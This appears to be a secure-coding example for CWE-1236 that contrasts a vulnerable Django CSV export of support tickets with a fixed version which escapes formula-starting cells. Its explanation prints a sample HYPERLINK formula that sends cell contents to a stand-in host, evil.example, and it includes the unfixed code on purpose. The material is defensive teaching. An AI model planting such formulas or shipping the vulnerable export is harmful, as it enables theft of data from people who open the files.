# CWE-1236
applicability: native
context: Django view exporting support tickets with the csv module

## Vulnerable
```python
import csv
from django.http import HttpResponse

def export_tickets(request):
    response = HttpResponse(content_type="text/csv")
    response["Content-Disposition"] = 'attachment; filename="tickets.csv"'
    writer = csv.writer(response)
    writer.writerow(["id", "customer_email", "subject", "amount"])
    for t in Ticket.objects.order_by("id"):
>>>         writer.writerow([t.id, t.customer_email, t.subject, t.refund_amount])
    return response
```

## Secure
```python
import csv
from django.http import HttpResponse

FORMULA_START = ("=", "+", "-", "@", "\t", "\r", "\uff1d", "\uff0b", "\uff0d", "\uff20")

def cell(value):
    # Text that a spreadsheet would run as a formula gets a leading ' so it shows as text.
+++     if isinstance(value, str) and value.startswith(FORMULA_START):
+++         return "'" + value
    return value  # numbers stay numbers, so -5 is still -5

def export_tickets(request):
    response = HttpResponse(content_type="text/csv")
    response["Content-Disposition"] = 'attachment; filename="tickets.csv"'
    writer = csv.writer(response)
    writer.writerow(["id", "customer_email", "subject", "amount"])
    for t in Ticket.objects.order_by("id"):
+++         writer.writerow([cell(t.id), cell(t.customer_email), cell(t.subject), cell(t.refund_amount)])
    return response
```

## Why
`csv.writer` quotes commas, quotes and newlines correctly, so the file is valid CSV. It doesn't know about spreadsheets, though: a ticket subject such as `=HYPERLINK("https://evil.example/?d="&B2&B3,"Open")` is written as it is, and Excel runs it when a staff member opens the export.

## Fix
`cell()` prefixes `'` to any string that starts with a formula character (including tab, CR and the full-width forms), so the spreadsheet shows it as text. Non-strings such as the integer `id` and the `Decimal` amount are passed through unchanged, so negative numbers are still numbers. Every column goes through the same helper, so a column added later won't be missed.
